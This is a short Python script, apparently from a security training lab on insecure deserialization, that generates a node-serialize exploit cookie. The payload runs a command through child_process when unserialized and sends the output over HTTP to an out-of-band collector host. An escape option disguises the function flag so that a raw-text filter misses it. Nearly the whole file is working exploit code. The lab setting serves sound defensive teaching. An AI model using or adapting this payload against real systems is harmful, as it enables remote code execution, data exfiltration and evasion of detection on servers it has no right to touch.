#!/usr/bin/python3 -I
"""Lab payload (A08 insecure-deserialization): a preferences cookie that node-serialize runs.

    nodeser.py <mode> id|hostname [--escape] [--cookie]

The theme is a function that node-serialize's unserialize() calls (the _$$ND_FUNC$$_ flag and a trailing ()). It runs
the one command, without a shell, and sends its output once to the collector's Callbacks page for that mode.
--escape writes the flag's first "_" as \\u005f: JSON reads it back the same, a raw-text search finds nothing.
--cookie prints the cookie's value (base64 of the JSON) instead of the JSON."""
import argparse, base64, json

FLAG = "_$$ND_FUNC$$_"
CALLBACK = "http://10.68.0.20:8000/oob/%s/"  # the collector on nordvik; it keeps at most 200 characters
p = argparse.ArgumentParser(prog="nodeser.py", description=__doc__.split("\n\n")[0])
p.add_argument("mode", choices=("vulnerable", "naive", "fixed"))
p.add_argument("command", choices=("id", "hostname"))
p.add_argument("--escape", action="store_true", help="write the flag's first character as \\u005f")
p.add_argument("--cookie", action="store_true", help="print base64 of the JSON")
a = p.parse_args()
run = ("function(){const out=require('child_process').execFileSync('%s').toString().trim().slice(0,200);"
       "require('http').get('%s'+encodeURIComponent(out)).on('error',()=>{});return 'light'}()") % (a.command, CALLBACK % a.mode)
text = json.dumps({"theme": FLAG + run, "lang": "sv"}, separators=(",", ":"))
if a.escape:
    text = text.replace(FLAG, "\\u005f" + FLAG[1:], 1)
print(base64.b64encode(text.encode()).decode() if a.cookie else text)
